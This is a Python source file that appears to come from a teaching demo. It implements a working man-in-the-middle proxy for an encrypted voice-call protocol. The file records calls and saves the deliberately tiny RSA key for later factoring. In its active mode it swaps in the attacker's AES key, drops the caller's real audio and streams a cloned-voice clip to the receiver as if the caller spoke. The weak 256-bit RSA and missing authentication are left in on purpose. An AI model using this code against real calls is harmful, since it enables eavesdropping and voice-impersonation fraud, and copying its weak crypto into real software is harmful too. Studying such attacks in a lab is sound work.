# mitm_core.py
# The REUSABLE heart of the man-in-the-middle attack - ADVANCED (live call) version.
#
# A call is: B -> A public key, then A -> B the RSA-locked AES key, then a STREAM of
# A -> B audio frames until A hangs up (see network.py). This file sits in the middle
# of one such call. It has TWO modes:
#
#   PASSIVE (eavesdrop):
#       Relay everything untouched so the call works normally, but RECORD it to the
#       "captured" folder. To the attacker it is only static now; later:
#           * break the tiny RSA key with yafu (rsa_break.py)  -> recover the AES key
#           * decrypt the recorded frames (decrypt_call.py)    -> hear A's real words
#       (the GUI's "Break RSA & hear the call" button does both). A and B never notice.
#
#   ACTIVE (take over the call):
#       BLOCK the sender A and continue the call with the receiver B AS IF we were A.
#       We let A finish its handshake (so A thinks the call connected), but we hand B
#       OUR OWN AES key instead of A's - so WE control what B can decrypt. Then we
#       stream a pre-made cloned-voice clip (fake.wav, made with voice_clone.py / XTTS)
#       to B. A's real audio is read and dropped, never reaching B. Because this build
#       has NO HMAC and no real authentication, B plays our clone as if A had spoken.
#
# The SAME class is used by hacker_app.py (GUI), mitm.py (CLI) and
# demo_mitm_localhost.py (one-laptop rehearsal), so it is trusted once.
#
# It knows nothing about ARP spoofing / WinDivert - it just talks to a socket that A
# has (knowingly or not) connected to. Getting A's connection here is arp_mitm.py's job.

import os
import time
import socket
import threading

import config
from network import receive_block, send_block
from crypto_aes import make_aes_key, aes_encrypt
from crypto_rsa import rsa_encrypt
from audio import save_wav, load_wav

# Where captured calls are saved on disk (next to the .exe when frozen).
CAPTURE_FOLDER = os.path.join(config.BASE_DIR, "captured")

# How many seconds of audio one frame is (FRAME_CHUNKS mic chunks). We pace the
# cloned voice to B at this speed so it sounds like a real, live call.
FRAME_SECONDS = config.FRAME_CHUNKS * config.CHUNK / config.SAMPLE_RATE
FRAME_BYTES = config.FRAME_CHUNKS * config.CHUNK * config.SAMPLE_WIDTH


def _noop(*args, **kwargs):
    pass


def _default_clone_audio():
    # By default the cloned voice is fake.wav next to the program (made earlier with
    # voice_clone.py). load_wav raises if it is missing / wrong format - the caller
    # catches that and falls back to a plain passive relay for that call.
    return load_wav(os.path.join(config.BASE_DIR, "fake.wav"))


class MitmProxy:
    """A relay that sits between caller A and receiver B for one call.

    Callbacks (all optional) let a GUI watch without this file importing GUI code:
        on_log(text)                               - a line of progress text
        on_capture(kind, data, description,        - something was captured; kind is
                   noise_path=None)                  "pubkey" / "sealedkey" / "frame"
                                                     / "recorded"
        get_attack_mode() -> bool                  - read once per call; True = TAKE OVER
        get_clone_audio() -> bytes                 - the cloned voice (raw PCM) to play
                                                     to B in active mode
    """

    def __init__(self, receiver_ip, forward_port=None, listen_port=None,
                 on_log=None, on_capture=None, get_attack_mode=None,
                 get_clone_audio=None):
        self.receiver_ip = receiver_ip
        self.forward_port = forward_port if forward_port is not None else config.PORT
        self.listen_port = listen_port if listen_port is not None else config.PORT
        self.on_log = on_log or print
        self.on_capture = on_capture or _noop
        self.get_attack_mode = get_attack_mode or (lambda: False)
        self.get_clone_audio = get_clone_audio or _default_clone_audio

        self._server = None
        self._running = False

    # ---- the cloned-voice streamer (active mode) ------------------------
    def _stream_clone(self, receiver_conn, b_key, clone_pcm, stop):
        # Keep sending the cloned clip to B, frame by frame, paced like a live call,
        # until A hangs up (stop is set). We loop the clip so B keeps "hearing A"
        # for as long as the call lasts.
        frames = [clone_pcm[i:i + FRAME_BYTES]
                  for i in range(0, len(clone_pcm), FRAME_BYTES)]
        if not frames:
            return
        try:
            while not stop.is_set():
                for frame in frames:
                    if stop.is_set():
                        return
                    iv, ciphertext = aes_encrypt(b_key, frame)   # OUR key, so B can read it
                    send_block(receiver_conn, iv + ciphertext)
                    stop.wait(FRAME_SECONDS)                     # pace it; interruptible
        except (ConnectionError, OSError):
            return                                               # B hung up

    # ---- one whole call -------------------------------------------------
    def handle_one_call(self, sender_conn):
        # Read the attack flag ONCE, so flipping a GUI toggle mid-call cannot change
        # the behaviour half-way through.
        attack = bool(self.get_attack_mode())

        # In active mode we need the cloned voice up front. If it cannot be loaded
        # (no fake.wav yet), warn and fall back to a plain passive relay so the call
        # still works instead of dying.
        clone_pcm = None
        if attack:
            try:
                clone_pcm = self.get_clone_audio()
            except Exception as error:
                self.on_log("No cloned voice clip to play (" + str(error)
                            + ") - falling back to PASSIVE relay for this call.")
                attack = False

        # Open our own connection onward to the REAL receiver B.
        self.on_log("Connecting onward to receiver B at " + self.receiver_ip
                    + ":" + str(self.forward_port))
        receiver_conn = socket.create_connection(
            (self.receiver_ip, self.forward_port), timeout=config.TIMEOUT_SECONDS)

        stamp = time.strftime("%H-%M-%S")
        os.makedirs(CAPTURE_FOLDER, exist_ok=True)
        stop_clone = threading.Event()
        clone_thread = None
        try:
            # Handshake block 1:  B -> A   RSA public key. Public, so we relay it to A
            # unchanged - but we also SAVE it: this tiny key is what yafu will factor.
            public_key = receive_block(receiver_conn)
            send_block(sender_conn, public_key)
            pub_path = os.path.join(CAPTURE_FOLDER, stamp + "_pubkey.pem")
            with open(pub_path, "wb") as f:
                f.write(public_key)
            self.on_log("[1] Relayed + saved B's RSA public key (" + str(len(public_key)) + " bytes)")
            self.on_capture("pubkey", public_key,
                            "B's RSA public key. It is TINY (256-bit) on purpose - yafu can "
                            "factor it and hand us the private key. Saved to " + os.path.basename(pub_path))

            # Handshake block 2:  A -> B   the AES key, locked with RSA.
            sealed_key = receive_block(sender_conn)
            if attack:
                # TAKE OVER: we do NOT give B the key A chose. We make OUR OWN AES key,
                # lock it with B's real public key and send that instead. Now B shares
                # a key with US, not with A - so we decide what B can decrypt.
                b_key = make_aes_key()
                send_block(receiver_conn, rsa_encrypt(public_key, b_key))
                self.on_log("[2] ACTIVE: ignored A's key and gave B OUR key - we now control the call to B.")
            else:
                # PASSIVE: just relay A's sealed key so A and B share a key we can't read.
                b_key = None
                send_block(receiver_conn, sealed_key)
                self.on_log("[2] Captured + relayed the RSA-locked AES key (" + str(len(sealed_key)) + " bytes)")
            sealed_path = os.path.join(CAPTURE_FOLDER, stamp + "_sealedkey.bin")
            with open(sealed_path, "wb") as f:
                f.write(sealed_key)
            self.on_capture("sealedkey", sealed_key,
                            "The AES key A chose, sealed with RSA. Useless now - but crack the RSA "
                            "key and this unlocks what A actually said. Saved to " + os.path.basename(sealed_path))

            # In active mode, start streaming the cloned voice to B right away.
            if attack:
                clone_thread = threading.Thread(
                    target=self._stream_clone,
                    args=(receiver_conn, b_key, clone_pcm, stop_clone), daemon=True)
                clone_thread.start()

            # The live stream:  A -> B   one audio frame at a time, until A hangs up.
            # We save every ORIGINAL frame (what A really said) so we can decrypt it
            # later. PASSIVE forwards each frame to B; ACTIVE drops it (A is blocked).
            frames_path = os.path.join(CAPTURE_FOLDER, stamp + "_frames.bin")
            frames_file = open(frames_path, "wb")
            ciphertext_accum = bytearray()     # for the "hear the static" playback
            count = 0
            if attack:
                self.on_log("[3] A is BLOCKED - B is hearing our cloned voice instead. "
                            "Recording what A really says (for later decryption) ...")
            else:
                self.on_log("[3] Call is live - relaying A -> B and recording every frame ...")
            try:
                while True:
                    try:
                        packet = receive_block(sender_conn)
                    except (ConnectionError, OSError):
                        break                  # A hung up

                    # Record the REAL frame: [4-byte length][packet].
                    frames_file.write(len(packet).to_bytes(4, "big"))
                    frames_file.write(packet)
                    ciphertext_accum += packet[config.AES_BLOCK_SIZE:]   # skip the IV
                    count += 1

                    # PASSIVE: forward A's real frame to B. ACTIVE: drop it (the clone
                    # thread is what B hears now).
                    if not attack:
                        try:
                            send_block(receiver_conn, packet)
                        except (ConnectionError, OSError):
                            break              # B hung up

                    # Show the stream growing (the GUI coalesces these into one row).
                    self.on_capture("frame", packet,
                                    "Live voice frame #" + str(count)
                                    + (" (A BLOCKED - dropped, B hears our clone)" if attack else ""))
            finally:
                frames_file.close()
                stop_clone.set()               # tell the clone streamer to stop
                if clone_thread is not None:
                    clone_thread.join(timeout=2)

            # Save the captured ciphertext as a .wav so it can be PLAYED - it is just
            # static until the RSA key is broken.
            noise_path = os.path.join(CAPTURE_FOLDER, stamp + "_static.wav")
            try:
                save_wav(noise_path, bytes(ciphertext_accum))
            except Exception:
                noise_path = None

            self.on_log("[3] Call ended - recorded " + str(count) + " frame(s) to "
                        + os.path.basename(frames_path))
            self.on_capture("recorded", bytes(ciphertext_accum),
                            "Whole call recorded (" + str(count) + " frames). Right now it is only "
                            "static. Next: break the RSA key, then decrypt it to hear A.",
                            noise_path=noise_path)

        finally:
            stop_clone.set()
            receiver_conn.close()

    # ---- the accept loop -------------------------------------------------
    def serve_forever(self, on_ready=None):
        os.makedirs(CAPTURE_FOLDER, exist_ok=True)
        self._server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        # A proxy benefits from quick re-binding across runs; this is the attacker,
        # not the receiver, so SO_REUSEADDR is fine here.
        self._server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self._server.bind(("0.0.0.0", self.listen_port))
        self._server.listen(5)
        self._running = True
        self.on_log("Proxy listening on port " + str(self.listen_port) + " ...")
        if on_ready:
            on_ready()

        while self._running:
            try:
                sender_conn, sender_address = self._server.accept()
            except OSError:
                break                          # socket was closed by stop()
            sender_conn.settimeout(config.TIMEOUT_SECONDS)
            self.on_log("Intercepted a call from " + sender_address[0])
            try:
                self.handle_one_call(sender_conn)
            except Exception as error:
                self.on_log("Error while relaying the call: " + str(error))
            finally:
                try:
                    sender_conn.close()
                except Exception:
                    pass

    def stop(self):
        self._running = False
        if self._server is not None:
            try:
                self._server.close()
            except Exception:
                pass
            self._server = None
